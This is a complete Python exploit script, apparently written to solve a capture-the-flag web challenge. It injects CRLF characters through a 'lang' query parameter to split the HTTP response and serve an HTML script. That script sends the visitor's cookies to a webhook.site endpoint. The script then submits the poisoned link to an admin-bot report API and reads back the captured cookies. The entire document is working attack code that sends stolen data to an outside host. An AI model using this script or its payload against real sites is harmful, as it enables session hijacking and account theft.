import json, sys, time, urllib.parse, urllib.request
WEB, BOT = sys.argv[1].rstrip("/"), sys.argv[2].rstrip("/")
H = {"User-Agent": "ctf-solver", "Accept": "application/json"}
tok = json.load(urllib.request.urlopen(urllib.request.Request("https://webhook.site/token", b"{}", {**H, "Content-Type": "application/json"}), timeout=20))["uuid"]
js = f"<script>location='https://webhook.site/{tok}?c='+encodeURIComponent(document.cookie)</script>"
path = "?lang=" + urllib.parse.quote("en\r\nContent-Type: text/html\r\n\r\n" + js)
r = urllib.request.urlopen(WEB + "/" + path, timeout=20)
print("direct:", r.headers.get("Content-Type"), r.read()[:120], flush=True)
print(urllib.request.urlopen(urllib.request.Request(BOT + "/api/report", json.dumps({"path": path}).encode(), {"Content-Type": "application/json"}), timeout=60).read())
time.sleep(3)
for x in json.load(urllib.request.urlopen(urllib.request.Request(f"https://webhook.site/token/{tok}/requests?sorting=newest", headers=H), timeout=20)).get("data", []):
    print(x.get("query"))
urllib.request.urlopen(urllib.request.Request(f"https://webhook.site/token/{tok}", method="DELETE", headers=H), timeout=20)
print("token deleted")
